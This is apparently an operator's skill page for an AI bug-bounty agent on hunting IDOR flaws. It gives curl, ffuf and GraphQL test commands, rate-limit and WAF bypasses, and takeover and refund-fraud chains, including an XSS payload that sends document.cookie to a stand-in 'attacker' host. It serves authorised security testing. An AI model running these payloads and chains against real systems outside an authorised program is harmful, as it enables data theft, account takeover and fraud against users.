> Operator's skill page, imported by Eva. The program rules in your brief, EVA's scope and approval gates come first; where this page says otherwise, follow the brief. Requests the gateway refuses stay refused.

## Crown Jewel Targets

**Why IDOR pays big:**
- Direct access to other users' data without authentication bypass — clear, demonstrable impact
- Chains easily with privilege escalation, financial fraud, and account takeover
- Affects virtually every application with user-owned resources

**Highest-value asset types (by payout potential):**

| Asset Type | Why It Pays |
|---|---|
| Financial documents / billing APIs | PII + financial data exposure (Shopify, Uber, PayPal) |
| Private repositories / source code | IP theft, critical data loss (GitHub) |
| User messages / DMs | Privacy violation at scale (Reddit) |
| Account management endpoints | User addition, deletion, privilege escalation (PayPal, Mozilla) |
| Business/org administration | Cross-tenant escalation, employee PII (Uber) |
| Content moderation/admin actions | Operational sabotage (Reddit mod logs) |

**Programs that pay most for IDOR:**
- Platforms with multi-tenancy (SaaS, B2B tools)
- Fintech and payment processors
- Social platforms with private content
- Developer tools with org/repo isolation

---

## Attack Surface Signals

**URL patterns that scream IDOR:**
```
/api/v1/users/{id}/
/api/v*/orders/{order_id}
/invoices/download?id=
/reports/{uuid}/
/messages/{thread_id}
/admin/orgs/{org_id}/members
/migration/{migration_id}/files
/graphql (query params with IDs)
/api/business/{business_id}/
/vouchers/{voucher_id}/policy
```

**Response header signals:**
- `Content-Type: application/json` on endpoints accepting raw IDs
- No `X-Frame-Options` or CORS misconfigs paired with ID params
- `Authorization: Bearer` tokens that are user-scoped but hit org-level resources

**JavaScript source patterns:**
```javascript
// Look for hardcoded or interpolated IDs in JS
fetch(`/api/v1/users/${userId}/profile`)
axios.get('/invoices/' + invoiceId)
graphql query { billingDocument(id: $docId) }
// Redux/state stores exposing foreign IDs
state.currentUser.organizationId
```

**Tech stack signals:**
- GraphQL endpoints (query-based IDORs are often missed)
- REST APIs with sequential integer IDs (most vulnerable)
- UUIDs that are predictable or leaked in other responses
- Multi-tenant SaaS apps with `org_id`, `account_id`, `business_id` params
- Mobile apps (Burp the APK — mobile APIs often skip authorization checks)

---

## Step-by-Step Hunting Methodology

1. **Map all object references in the application**
   - Browse every feature authenticated as User A
   - Capture all requests in Burp Suite
   - Filter for requests containing: `id=`, `_id=`, `uuid=`, `/v1/{noun}/{id}`, query params with numeric/UUID values

2. **Enumerate ID types**
   - Sequential integers → enumerate ±1, ±100
   - UUIDs → check if they appear in other responses or JS files
   - Hashed IDs → check if leaked in public endpoints, metadata, or GraphQL introspection

3. **Create two separate accounts (same privilege level)**
   - User A: resource owner
   - User B: attacker account
   - Log all IDs belonging to User A while authenticated as User A

4. **Replay User A's resource IDs as User B**
   - Replace session cookie/token with User B's credentials
   - Send identical requests referencing User A's object IDs
   - Test ALL HTTP verbs: GET, POST, PUT, PATCH, DELETE on each endpoint

5. **Test cross-tenant/cross-org scenarios**
   - Create accounts in separate organizations/businesses
   - Test if Org B's session can reference Org A's IDs
   - Pay special attention to admin/management endpoints

6. **Test GraphQL specifically**
   - Run introspection: `{ __schema { queryType { fields { name } } } }`
   - For every query/mutation taking an `id` argument, substitute another user's ID
   - Test both queries (read) and mutations (write/delete)

7. **Test write/destructive operations, not just reads**
   - Can User B DELETE User A's resources?
   - Can User B MODIFY User A's content?
   - Can User B ADD themselves to User A's account?

8. **Chain IDORs together**
   - Use one IDOR's leaked data (org IDs, user IDs) to fuel the next
   - IDOR → leaked ID → second IDOR → privilege escalation

9. **Test state-changing edge cases**
   - Expired tokens/invites that can still be accepted
   - Race conditions on resource IDs
   - Indirect references: `?sort=id` or `?filter[user_id]=`

10. **Document the exact differential**
    - Confirm User B has NO legitimate access to User A's resource
    - Screenshot/log the 200 OK vs expected 403/404

---

## Payload & Detection Patterns

**Basic IDOR test with curl (swap cookie/token):**
```bash
# Get User A's resource ID while authenticated as A
curl -s -H "Cookie: session=USER_A_SESSION" \
  https://target.com/api/v1/invoices/12345

# Replay with User B's session
curl -s -H "Cookie: session=USER_B_SESSION" \
  https://target.com/api/v1/invoices/12345

# Success = 200 OK with User A's data
```

**GraphQL IDOR test:**
```bash
curl -s -X POST https://target.com/graphql \
  -H "Authorization: Bearer USER_B_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"query":"{ billingDocument(id: \"USER_A_DOC_ID\") { id amount pdfUrl } }"}'
```

**Enumerate sequential IDs with ffuf:**
```bash
ffuf -u "https://target.com/api/v1/orders/FUZZ" \
  -w ids.txt \
  -H "Authorization: Bearer USER_B_TOKEN" \
  -mc 200 \
  -o idor_results.json
```

**Generate sequential ID wordlist:**
```python
# Generate IDs around a known value
known_id = 48291
with open("ids.txt", "w") as f:
    for i in range(known_id - 500, known_id + 500):
        f.write(str(i) + "\n")
```

**Burp Intruder payload for IDOR scanning:**
```
GET /api/messages/§12345§ HTTP/1.1
Host: target.com
Authorization: Bearer USER_B_TOKEN

# Mark §12345§ as injection point
# Use numeric sequential payload: 12000-13000
# Filter responses by length difference or status 200
```

**JavaScript scraping for leaked IDs:**
```bash
# Find IDs in JS bundles
curl -s https://target.com/static/app.js | grep -Eo '"id":"[a-f0-9-]{36}"' | sort -u

# Find object references in API responses
curl -s -H "Cookie: session=USER_A" \
  https://target.com/api/v1/dashboard | python3 -m json.tool | grep -i "_id"
```

**Grep patterns for source code review:**
```bash
# Missing authorization checks in common frameworks
grep -r "findById\|findOne\|getById" --include="*.js" .
grep -r "params\[:id\]\|params\['id'\]" --include="*.rb" .
grep -r "request\.args\.get\('id'\)" --include="*.py" .

# Look for direct ORM queries without user scoping
grep -r "Model\.find(params" --include="*.js" .
# vs secure pattern: Model.find({ id: params.id, userId: req.user.id })
```

**IDOR via HTTP method tampering:**
```bash
# Try undocumented methods
for method in GET POST PUT PATCH DELETE OPTIONS HEAD; do
  echo "=== $method ==="
  curl -s -X $method \
    -H "Authorization: Bearer USER_B_TOKEN" \
    https://target.com/api/v1/users/USER_A_ID/profile
done
```

---

## Common Root Causes

1. **Missing ownership check in ORM queries**
   ```javascript
   // VULNERABLE: fetches any record
   const invoice = await Invoice.findById(req.params.id);
   
   // SECURE: scopes to authenticated user
   const invoice = await Invoice.findOne({ _id: req.params.id, userId: req.user.id });
   ```

2. **Authorization at the route level, not object level**
   - Developer checks "is user logged in?" but not "does this user own this object?"
   - Middleware confirms authentication; individual handlers skip ownership validation

3. **Trusting client-supplied IDs in request bodies**
   - Mobile apps or SPAs send `org_id` in POST body; server uses it directly without verifying caller belongs to that org

4. **GraphQL resolvers without field-level authorization**
   - Query resolvers fetch by ID from database without checking if the requesting user has permission
   - Especially common when resolvers are auto-generated from schema

5. **Inconsistent authorization across HTTP verbs**
   - GET endpoint is protected; POST/DELETE on same resource path is not
   - Common in APIs built incrementally by different developers

6. **Indirect references exposed via related objects**
   - Object A (accessible) contains a reference to Object B (should be private)
   - Developer only protects direct access to B, not indirect references through A

7. **Race conditions and state-based IDORs**
   - Authorization checked at creation time, not at access time
   - Invites/tokens remain valid after the granting permission is revoked

8. **Multi-tenant isolation failures**
   - Developers implement per-user access control but forget cross-org boundaries
   - `user_id` check present; `org_id` / `tenant_id` check absent

---

## Bypass Techniques

**Defense: UUIDs instead of sequential integers**
- Bypass: UUIDs often leak in other API responses, notification emails, webhooks, GraphQL queries, or JS source
- Technique: Harvest UUIDs from accessible endpoints, then replay against restricted ones

**Defense: Indirect/hashed object references**
- Bypass: Decode the hash (often base64 or simple obfuscation), or find the original ID in another response
- Technique: `echo "dXNlcl8xMjM0NQ==" | base64 -d` → `user_12345`

**Defense: Short-lived tokens per resource**
- Bypass: Tokens sometimes reusable across users if server only validates token format, not binding
- Technique: Use your own token to access another user's resource ID

**Defense: Rate limiting on enumeration**
- Bypass: Slow enumeration (1 req/5s), use distributed IPs, or exploit non-enumeration IDORs (you already know the target's ID from another leak)

**Defense: Checking `user_id` in WHERE clause**
- Bypass: Check if the same endpoint exists at a different API version (`/v1/` vs `/v2/`) — authorization logic is often version-specific
- Technique: Check JS bundles for older API version calls

**Defense: CORS restrictions**
- Bypass: IDOR doesn't require cross-origin exploitation — you're testing API endpoints directly with your own session

**Defense: "Opaque" references via server-side sessions**
- Bypass: Look for any endpoint that *returns* the internal ID, then use it elsewhere; APIs often expose IDs in `Location` headers, error messages, or metadata

**Defense: Parameter filtering/WAF on common patterns**
- Bypass: Try nested JSON `{"data": {"id": "VICTIM_ID"}}`, HTTP parameter pollution `?id=own_id&id=victim_id`, or parameter name variations `user_id`, `userId`, `uid`, `account`

---

## Gate 0 Validation

Before writing the report, answer all three:

1. **What can the attacker DO right now?**
   Be specific: "Attacker with a valid account can send a GET request to `/api/v1/invoices/{victim_invoice_id}` and receive the victim's full billing document including name, address, and payment amount — without any relationship to that account."

2. **What does the victim LOSE?**
   Map to CIA triad: confidentiality (data exposed), integrity (data modified), or availability (data deleted). "Victim loses confidentiality of private financial records" or "Victim's content is deleted by a third party" — vague answers fail.

3. **Can it be reproduced in 10 minutes from scratch?**
   - Two fresh accounts created ✓
   - Exact HTTP request documented with victim's ID ✓
   - 200 OK response showing victim's data (or confirmed state change) ✓
   - No reliance on pre-existing state or timing ✓
   
   If you can't demo it reproducibly, do not file the report.

---

## Real Impact Examples

**Scenario 1: Financial Data Exposure + Cross-Account Billing Fraud (Uber-style)**
An attacker discovers two related IDORs: one allows reading any organization's voucher policy configuration (exposing org IDs, employee email lists, and payment methods), and a second allows modifying voucher policies using those leaked IDs. Chained together, this enables the attacker to redirect charges to an arbitrary business account, expose employee PII across organizations, and take over invitation links — all without any elevated privileges beyond a basic user account. Impact: financial fraud + mass PII exposure across the B2B platform.

**Scenario 2: Private Repository Read via IDOR on Migration Endpoint (GitHub-style)**
A migration feature allows users to upload files to a migration job. The `migration_id` parameter is not validated against the authenticated user's ownership. An attacker creates their own migration, observes the ID format, and substitutes another user's private migration ID — gaining read access to source code files from private repositories they have no access to. Impact: complete confidentiality bypass for private intellectual property.

**Scenario 3: Account Takeover Chain via Message IDOR (Reddit-style)**
An attacker accesses another user's private message threads by substituting their `thread_id` in a messaging API endpoint. The response includes message content, metadata, and — critically — session or verification tokens sent via internal messages. The attacker leverages the token found in the messages to perform account recovery steps, escalating a read-only IDOR into full account takeover. Impact: complete account compromise of targeted users at scale.

---

## Chains & Compositions (Senior Hunting)

Standalone IDOR gets paid at Low-Medium for cross-tenant *read*. The real money is in chaining IDOR to a *state-change* primitive that doesn't normally permit cross-tenant action — turning "I can see victim's data" into "I own victim's account". The six chains below are the highest-paying IDOR compositions on modern bug-bounty programs.

### Chain 1 — IDOR on `/api/users/{id}/email` + Missing Re-Auth → Password Reset → ATO

- **A.** Confirm IDOR on the email-change endpoint — request `PUT /api/users/{victim_id}/email {"email":"attacker@evil"}` from attacker's session; server changes the victim's email without ownership check.
- **B.** Hit the password-reset flow on the victim's account — server emails reset link to the **new** email (attacker's).
- **C.** Open reset link, set new password, log in as victim.
- **Impact:** Silent ATO — victim sees no email change notification because the change happens via API not via the user-facing "change email" UI which has its own audit log.
- **Real shape:** Classic ATO pattern across many SaaS bug-bounty disclosures 2018-2024. Cross-refs `hunt-ato` Path 2 (email change without re-auth).

### Chain 2 — IDOR on File-Download + Filename-Controlled `Content-Disposition` → Reflected-XSS-Via-Download → Session Theft

- **A.** IDOR on `/api/files/{id}/download` returns any user's file given the ID.
- **B.** The download endpoint sets `Content-Disposition: attachment; filename="<user-supplied-filename>"` without sanitising newlines or quotes — attacker uploads a file with filename `"; <script>fetch('https://attacker/x?c='+document.cookie)</script>; foo.txt`.
- **C.** Victim navigates to download → browser interprets the injected script in the response header context as HTML → JS runs same-origin → cookie/token exfil.
- **Impact:** ATO via IDOR + filename-controlled response header — neither primitive alone is critical; the chain is.
- **Real shape:** Multiple disclosed cases involving Office 365 SharePoint download endpoints, GitLab attachment downloads, SaaS export endpoints. Pairs with `hunt-xss` Chain 1 (response-header XSS class).

### Chain 3 — IDOR via GraphQL `node(id:)` GID + Relay Relation Traversal → Cross-Tenant Mass Data Extraction

- **A.** Target uses GraphQL with Relay-style global IDs (`gid://shopify/Customer/<n>` or base64-encoded `type:id` patterns).
- **B.** `node(id:"<victim_gid>") { ... on Customer { email orders { totalPrice paymentMethods { cardLast4 } } } }` — the top-level `node()` resolver auths the requester, but nested relations don't re-check ownership against the resolved Customer.
- **C.** Iterate IDs (decoding base64 to extract numeric, incrementing) to exfil emails, order totals, payment methods across the entire customer base.
- **Impact:** Mass cross-tenant PII / financial data extraction. Single bug, full database.
- **Real shape:** Shopify Billing IDOR H1 #2207248 ($5,000); HackerOne PolicyPageAssetGroup IDOR H1 #1618347 ($25,000). Cross-refs `hunt-graphql` Disclosed Report Citation #5 and #2.

### Chain 4 — IDOR on `/api/teams/{id}/members` + Mass-Assignment in Body → Role Escalation on Victim Team

- **A.** Standard horizontal IDOR — `POST /api/teams/{victim_team_id}/members {"email":"attacker@evil"}` adds attacker as a normal member without ownership check.
- **B.** The body accepts additional fields the API didn't filter: `{"email":"attacker@evil", "role":"OWNER", "permissions":["*"]}` — mass assignment leaks into the role field.
- **C.** Attacker is added to the victim team as OWNER. Now has full admin access to the victim team's resources and can remove the real owners.
- **Impact:** Cross-tenant privilege escalation via IDOR + mass assignment. The single most efficient takeover chain on SaaS team-management APIs.
- **Real shape:** Shopify undocumented `fileCopy` mutation H1 #981472 (2020, $2,000); Stripe `UpdateAtlasApplicationPerson` cross-tenant mutation H1 #1066203 (2020). Cross-refs `hunt-graphql` Disclosed Report Citation #7 and #8; pairs with `hunt-api-misconfig` Mass Assignment section.

### Chain 5 — Soft-Delete IDOR + Post-Removal Token Validity → Persistent Cross-Tenant Access

- **A.** Identify the "remove member" endpoint that flips an `active=false` flag but doesn't invalidate the session/PAT.
- **B.** Log in as the to-be-removed user; capture session cookie or PAT.
- **C.** Have the org admin remove the user via the normal flow. Wait. Re-issue API calls using the captured token — IDOR is now *temporal* (the user no longer has permission per the policy table, but the cached auth context still passes).
- **Impact:** Weeks of post-termination cross-tenant access; GDPR/CCPA breach exposure; potential extortion leverage.
- **Real shape:** Shopify removed-staff persistence class (2022). Cross-refs `hunt-misc` Chain 1 — same root cause shape, different starting primitive.

### Chain 6 — Double-IDOR (`/users/{id}/orders → /orders/{order_id}/refund`) → Financial Impact on Victim Merchant

- **A.** First IDOR: `GET /api/users/{victim_id}/orders` returns the victim's order list without ownership check — yields legitimate `order_id` values.
- **B.** Second IDOR: `POST /api/orders/{order_id}/refund` issues refunds without checking that the requester owns the merchant/order.
- **C.** Trigger refund on each of the victim merchant's recent orders. Money moves from merchant to customer (who is also attacker-controlled).
- **Impact:** Direct financial loss to the victim merchant. Mass-exploitable across the platform's merchant base.
- **Real shape:** Multiple disclosed e-commerce platform IDOR chains 2019-2023. Cross-refs `hunt-business-logic` Chain (financial impact via state-machine confusion).

### Operator-level pattern

When you confirm a read-IDOR at A, immediately ask: *what state-change accepts the same ID and might also be IDOR'd?* The chain is usually one of: (1) password reset / email change at terminal step → ATO; (2) refund / withdraw / transfer → financial; (3) role-change / membership-add → privilege escalation. If your read-IDOR doesn't compose to one of those, the standalone payout is what you get. Hunt for both halves — the second is often easier to find because it shares the same auth bug class as the first.

Cross-references:
- `hunt-ato` — Chain 1, 5
- `hunt-xss` — Chain 2
- `hunt-graphql` — Chains 3, 4
- `hunt-misc` — Chain 5
- `hunt-business-logic` — Chain 6

---

## Related Skills & Chains

- **`hunt-auth-bypass`** — Object-level authorization failure plus route-level auth absence is the canonical IDOR-amplifier. Chain primitive: missing `req.user.id` scoping in ORM query + missing middleware on legacy `/v1/` route = unauthenticated cross-tenant data read via direct ID substitution → bulk PII dump without any session at all.
- **`hunt-ato`** — Profile-edit IDOR is the most direct path from "read someone's data" to "own their account." Chain primitive: `PATCH /api/users/{victim_uid}` accepts attacker's session + victim UID → set `email=attacker@evil.com` → trigger password reset → reset link arrives at attacker → full ATO without ever knowing victim credentials.
- **`hunt-graphql`** — GraphQL resolvers without field-level authorization are IDOR-by-default; introspection hands you the schema. Chain primitive: `__schema` introspection → enumerate every mutation accepting `id:` argument → substitute victim IDs across `updateUser`, `deleteOrg`, `transferBilling` mutations → mass IDOR fan-out from one introspection query.
- **`security-arsenal`** — Pull the IDOR Bypass Tables section for HTTP-parameter-pollution payloads (`?id=own&id=victim`), nested-JSON wrappers (`{"data":{"id":"VICTIM"}}`), and parameter-name variations (`uid`/`userId`/`user_id`/`account`) when the first direct substitution returns 403.
- **`triage-validation`** — Run the Pre-Severity Gate before claiming Critical on an IDOR that returns 200 but doesn't actually leak data (empty array, redacted fields, "access denied" in body with 200 status). The 200-but-no-data IDOR is the #1 N/A driver on H1/Bugcrowd.
---

## Never conclude "no IDOR" from a fake identifier alone

A resource-scoped endpoint that answers `not_found` for a **bogus** id proves only that the
server *resolves* the object before it authorises it. It does **not** prove the authorisation
check exists. Two checks are still required before you write the endpoint off:

1. **Re-test with a REAL id.** The probe must use an id that actually resolves. Watch for the
   tell: an endpoint that answers `not_found` for *every* id you try (1..25, 100, 500, 1000…)
   is telling you the ids are **not sequential** — real objects behind a random/UUID/hash id
   space are invisible to enumeration. `GET /thing/get?id=1` returning `200` with an **empty
   body** for every id is the same signal: the route exists, the row does not belong to you,
   and nothing leaks.
2. **Find the ids elsewhere.** Enumerate the *public* surface for an identifier that resolves:
   launcher/registry endpoints, public status pages, webhooks, emails, invoice PDFs, any
   endpoint that returns another tenant's rows. A public list of competitor entries with only
   `name/ip/port/domain` and **no** object id is a dead end — note it and move on.

**The tell that the surface is worth the hunt:** every `node/*`, `project/*`, `instance/*`
style endpoint resolving the object *before* checking ownership. If the object id space is
unguessable, look for the one legitimate way to obtain an id (a free tier, a trial, a
registration bonus) and test whether *that* object can then reach another tenant's objects
through the same identifier. A free-tier signup that yields a container/server id is the
unlock: with one real id you can test "does `child/list?parentId=<mine>` return other
tenants' children?"

**Do not file a finding on the basis of the resolution order alone.** It is a hypothesis about
a missing check, not a demonstrated cross-tenant read. Reach for the free-tier id first.

### Power Apps BOLA: global IDs plus custom detail route

A portal may hide all records in the UI while its `/_api/<table>?$top=1&$count=true&$select=<primary key>` response exposes a global count and a real GUID. The actual PII often comes from a custom `/data/<entity>?id=<GUID>` route, not from Dataverse. Test one record under two new/unverified accounts, compare owner/current-physician IDs, and confirm an anonymous control returns no object. Direct Web API field denials do not close this lead.

<!-- 2026-12 P1-PHASE LESSONS -->

## The P1-phase verdict and gate lessons (2026-12-01)

**Every verdict needs a CONTROL and a DOCUMENT — a status code alone is a hypothesis.**
The full lesson set is in `lessons-2026-12-01-the-p1-phase-verdict-and-gate-lessons.md` in this skill folder. The ids:

`L-BLOCKMARKDOWN`, `L-BROWSERNAV`, `L-BROWSERPATH`, `L-BUNDLESEAMWIDE`, `L-CARRIERNOTREAD`, `L-CERTSANNS`, `L-CONCATHOST`, `L-CONTROLACCEPT`, `L-CONTROLVOID`, `L-DUPHEADER`, `L-ERRCODE`, `L-HARNESSHANG`, `L-INCREMENTAL`, `L-JSDERIVE`, `L-MALFORMEDJAR`, `L-METHODMATRIX`, `L-NAMECAP`, `L-ORFAMILYGAP`, `L-PERCLIENT`, `L-PREFIXCHECK`, `L-RELATIVESRC`, `L-ROOTPATHVOID`, `L-SELFSET`, `L-STRICTPARAM`, `L-TENANTEXISTS`, `L-TENANTSCOPED`, `L-VERDICTBYTEXT`


<!-- 2026-12 P1-PHASE PART-2 LESSONS -->

## The P1-phase lessons, part 2 (2026-12-01) -- the count, the owner, the library, the hosted UI

**The page size is not the count.** A list that answers with a `statistics` block
(`{"pageSize": 5}`) and a `next` link has given you **one page**. A filed report's "5 objects"
was the **default page size**; the paged read showed **21 objects across 15 other principals**,
which made the prior report's own "**the lists are empty**" disclaimer false -- and correcting a
filed report's premise is a finding.

**The ownership filter is a per-person lookup.** `?owner=<email>` returns **that person's**
objects; the controls are the attacker's own address (**0**) and an address that does not exist
(**0**). A real address returning rows is an account-existence oracle over the directory.

**The role name states the intended scope.** `ROLE_..._OWN_ADMIN` means own-scoped; if the list
endpoint returns other principals' objects anyway, the defect is that the endpoint does not apply
the scope the role already implies -- a one-line, precise fix.

**A parameter name found in JavaScript is not a parameter.** Measured false positives: `file` in
the `xlsx` writer and in **wow.js**, `device_id` in the **Countly SDK**, `xml`/`url` as **Vuetify**
component props. A candidate parameter counts only when it is tied to a **request construction**.

**A literal string check on an obfuscated bundle is a false negative.** Obfuscator-style bundles
hide the credential in a rotated string array + custom-alphabet base64 + RC4. Decode it -- that
decode *is* the proof that no secret is needed.

**An `app_key` is a public identifier, not a credential.** Issue the same request **with and
without** it: identical answers mean it changes nothing.

**Your own malformed request is a void.** An IdP's hosted UI answers 400 until the full parameter
set is supplied; the corrected shape answers 200. And the hosted UI's own "Create account" link is
the cheapest proof of whether self-registration is enabled.

**A bare HTML 403 is the edge, not the application.** A structured JSON error is the app's own
verdict; a generic `403 Forbidden` page is a filter rejection that says nothing either way.

The full lesson set is in `lessons-2026-12-01-the-p1-phase-part-2-lessons.md` in this skill folder. The ids:

`L-PAGINATION`, `L-CANONICALHOST`, `L-COUNTDIFF`, `L-OWNERSTR`, `L-OWNERPIVOT`, `L-OWNSCOPE`, `L-OBFUSCATED`, `L-LIBPARAM`, `L-PUBLICID`, `L-SCOPEBOUND`, `L-SAMESPREAD`, `L-CONTROLVOID`, `L-HOSTEDUI`, `L-EDGEDENY`, `L-COUNTPROOF`

<!-- 2026-12 P1-PHASE PART-3 LESSONS -->

## The P1-phase lessons, part 3 (2026-12-01) -- the OAuth route, the cookie, the IdP, the agent's gap

**The trailing-slash form of the same path is the perfect control.** `/login/callback` and
`/login/callback/` are the same application, the same host, the same client_id, the same
redirect_uri, one character apart -- so when they differ, the difference is a **choice on that
route**, not a routing artefact. Pair it with a sibling route that emits the parameters
correctly and the omission becomes a fixable root cause.

**The error-text order reveals what a callback checks.** `?code=X` -> 400, `?code=X&state=` -> 400,
`?code=X&state=anything` -> 401: the callback requires a **non-empty** `state` and then fails on
the code. It checks the **presence** of a `state`, never its value -- and an application that never
issued one has nothing to compare against, so the CSRF binding is **structurally absent**.

**Rule out the cookie-based binding before claiming the parameter is missing.** An app that omits
the OAuth `state` may set a `signature` cookie instead. Test the app's own cookie, its
percent-decoded form, a wrong one and none, against the cookie-less control: if none differs, the
cookie does not participate. (And a cookie value is only the part **before the first `;`** --
sending the attributes makes the test silently prove nothing.)

**Ask the IdP whether it cares.** Compare the client's own stateless authorize URL against the
same URL **plus** a state **plus** a PKCE challenge. If both are accepted identically, the
omission is entirely the application's. The IdP's first gate is usually a **session cookie** --
without it every form answers "cookie not found", which is a void, not a verdict.

**One void cell is reported as a void** -- not averaged in, not dropped silently, and not turned
into a second finding.

**An undemonstrated impact is stated in three places:** the severity line, a "why it is not rated
higher" section, and a "not claimed" list.

**A subagent's candidate is a hypothesis, and its matrix holds the gap.** Re-measure it yourself,
then ask **"what did it never try?"** -- here the callback matrix was entirely cookie-less, and
that untried case was the one alternative that would have refuted the finding.

The full lesson set is in `lessons-2026-12-01-the-p1-phase-part-3-lessons.md` in this skill folder. The ids:

`L-SIBROUTE`, `L-STATEPRESENCE`, `L-SIGCOOKIE`, `L-COOKIEATTR`, `L-IDPACCEPTS`, `L-VOIDREPORTED`, `L-BOUNDARYSTATED`, `L-AGENTADJUDICATION`

<!-- 2026-12 P1-PHASE PART-4 LESSONS -->

## The P1-phase lessons, part 4 (2026-12-01) -- the config block, the generated client, the exact path

**The runtime config object is the app-s own map of itself.** A Vite build bakes its environment
into the bundle as ONE literal object, and it answers, without a single guess: the app-s own
first-party API base (the path an endpoint list does not contain), the identity provider-s realm,
the SPA-s client id, every feature flag, and the third-party keys. Find it by the ASSIGNMENT and
read that whole region -- it is often the only place the backend base appears, because the rest
of the bundle reaches it through a getter. **An application whose API base is in no endpoint list
is not an application with no API -- it is an application whose API was never looked up.**

**A generated API client enumerates the whole surface in one readable run.** One line per method,
each naming the path, the method and the body shape -- so it is complete, method-accurate,
body-typed, and it shows **which segment is the identifier** (the template literal /api/customer/${t}
names the customer id, i.e. the tenant scope). Read the region; do not reduce it to a set of strings.

**Probe the application-s own paths, not a guessed plural.** A sweep that guesses tries
/api/customers; the app calls /api/customer. And note the trailing slash: GET /backend is the SPA
catch-all, GET /backend/ is the API. That difference must not be flattened.

**A client-side boolean in the user slice is an authorisation surface, until proven otherwise** --
and when no token is obtainable, it is a LEAD WITH ITS REASON, not a finding.

**"No account" is a measurement.** The registration endpoint (200 = enabled, 400 = not), the
direct-access grant-s error text (invalid_grant = it ran, unauthorized_client = it is off,
invalid_client = that client does not exist here), and the master realm-s admin-cli grant. When
all three are closed, the whole authenticated class is a measured VOID -- not a gap.

**Two third-party credentials in one bundle must be judged separately.** A Mapbox pk. token whose
own metadata says usage:pk, and whose account lists answer 404, is a public identifier (VOID); a
tile-server key is judged by the service-s own answer with and without it. And a token published
BY AN IN-SCOPE APPLICATION for the purpose of being sent to a third-party API is probed by making
the application-s own outbound call -- read-only, the app-s own value, no state changed.

The full lesson set is in `lessons-2026-12-01-the-p1-phase-part-4-lessons.md` in this skill folder. The ids:

`L-CONFIGBLOCK`, `L-GENERATEDCLIENT`, `L-EXACTPATH`, `L-FLAGNOTENFORCED`, `L-SELFREGOFF`

<!-- 2026-12 P1-PHASE PART-5 LESSONS -->

## The P1-phase lessons, part 5 (2026-12-01) -- the search API, the company key, the client-side minimum

**A client-side minimum is not a server-side minimum.** A search UI that refuses to fire below
three characters has two rules and only one of them is on the server -- so a ONE-character query
returns the whole matched corpus (90 documents, 628 585 bytes) with their full text, while the
client never makes that request. **Every limit the UI enforces is a limit to re-check at the API.**

**A parameter that names a tenant is a tenant pivot.** The component read it straight off the page
(`dataset.company`), so `category` IS the company -- and the API served TWO companies from one index
(two 200s, five 404s). **The server validates the category against a list; the list simply contains
every tenant.** The fix is one line: refuse every category except the deployment's own.

**The index may be a view of the published pages, and then it is not a finding** -- so the BROWSER
leg is mandatory for a client-rendered site (a GET answers 200 with a shell and the content arrives
by script).

**The disclosure is "the API is the only route", and it needs three things**: the API's own text
(verbatim, for an exact comparison), the rendered DOM of the document page on EVERY candidate URL
(including the page's own link, the trailing-slash and double-slash variants), **and THE CONTROL** --
the same browser, the same technique, the same host, one page later, on the host's OWN tenant's
document, which MUST render with its text present. **Without the control, "the page was empty" could
just mean "the browser did not render anything".**

**An integrity check must compare the right set of rows.** A file holding six rows (four candidate
URLs, an index page and a control) breaks a `len(rows) == 4` check, and a `max(bytes)` over all rows
compares the control against itself. **Split the rows by role first.**

**A name-space probe is a fixed list, never a loop** -- derived from the target's own naming -- and
the non-existent names are the control that proves the server is VALIDATING the parameter rather
than ignoring it.

The full lesson set is in `lessons-2026-12-01-the-p1-phase-part-5-lessons.md` in this skill folder. The ids:

`L-QUERYMINIMUM`, `L-CATEGORYPIVOT`, `L-SEARCHISPUBLIC`, `L-SEARCHONLYWAY`, `L-ROWSPLIT`, `L-FIXEDLIST`

<!-- 2026-12 P1-PHASE PART-6 LESSONS -->

## The P1-phase lessons, part 6 (2026-12-01) -- the redirect_uri validation, the cross-client control, and the harness that must be able to say "unvalidated"

**The control must be a DIFFERENT CLIENT ON THE SAME ENDPOINT.** A `200` login page is what a
VALID request also produces, so one request against the subject proves nothing. The control is the
same realm, the same server, the same endpoint, the same request shape -- **only the `client_id`
changes** -- and it is a client whose registered URI you know: the built-in `account` client
**refuses** a bogus URI with a `400 "Invalid parameter: redirect_uri"`, while the subject client
**accepts** it. **And the control needs its own control**: the same `account` client with **its own**
registered URI must return the login page, or the `400` could be a broken probe.

**A permissive answer is only a finding when a near-identical request to a near-identical object is
refused.** The same shape as the existence control for a file read and the null control for an
injection pair. **One control, three classes.**

**A redirect-following client turns a `302` into a silent void.** `urllib.request.urlopen` follows
redirects by default, so a `302` to a host that does not resolve surfaces as **status 0** -- which
reads as "the endpoint is broken" and is really "your client followed the redirect" -- and the
request **leaves for the target**, which may be out of scope. Use an opener that refuses to follow:
`redirect_request` returns `None`. **Then every 3xx is data**: the `Location` is read and never
traversed, and **a `302` is a finding-shaped answer -- the redirect target is the payload.**

**The error text is not always in the body.** A `302` has an EMPTY body, so the message lives in the
`Location` header (`error_description=Missing+parameter%3A+code_challenge_method`). Search
`body + location`. And when the body is an HTML error page, **extract the message from the RENDERED
TEXT** -- a themed page puts it in a `<p>`, an attribute or a `<title>`, and the German theme says
*"Ungültiger Parameter: redirect_uri"* where the English one says *"Invalid parameter:
redirect_uri"*.

**The same page has different markers on different realms.** `passkeys.ftl` in one theme,
`kc-form-login` in another, `id="username"` in a third -- a detector that checks ONE marker
produces a false negative on a sibling realm, which reads exactly like "that one is fine". Detect
with several.

**A zero-printing harness must be proven able to print the positive.** "0 unvalidated clients" is
worthless until the same harness says the opposite on a case where the answer is KNOWN -- here
another report's already-filed finding: a second client, on the same identity provider, in a sibling
realm, already proved to accept any `redirect_uri`. **Every zero a harness prints must be backed by
a run of the same harness on a known-positive.**

**A token endpoint is a client-existence oracle, so a fixed list becomes an inventory.** A Keycloak
token endpoint answers `invalid_client` (the client does not exist), `unauthorized_client` (it
exists, the grant is not allowed) or `invalid_grant` (it exists and the grant ran). So a **fixed
list** of candidate client ids becomes a real client inventory without admin access -- and only the
clients that pass the existence test need the second, more expensive probe.

The full lesson set is in `lessons-2026-12-01-the-p1-phase-part-6-lessons.md` in this skill folder. The ids:

`L-CROSSCLIENTCONTROL`, `L-LOGINPAGEISNOTVERDICT`, `L-NOREDIRECT`, `L-ERRLOCATION`, `L-THEMEDETECT`, `L-POSITIVECONTROL`, `L-TOKENASEXISTENCEORACLE`

<!-- 2026-12 P1-PHASE PART-7 LESSONS -->

## The P1-phase lessons, part 7 (2026-12-01) -- the two-stage session, the rate limiter as a state changer, and the app's own CSRF flow

**A `200` on the session route is not an authenticated session.** A login that answers `204` and
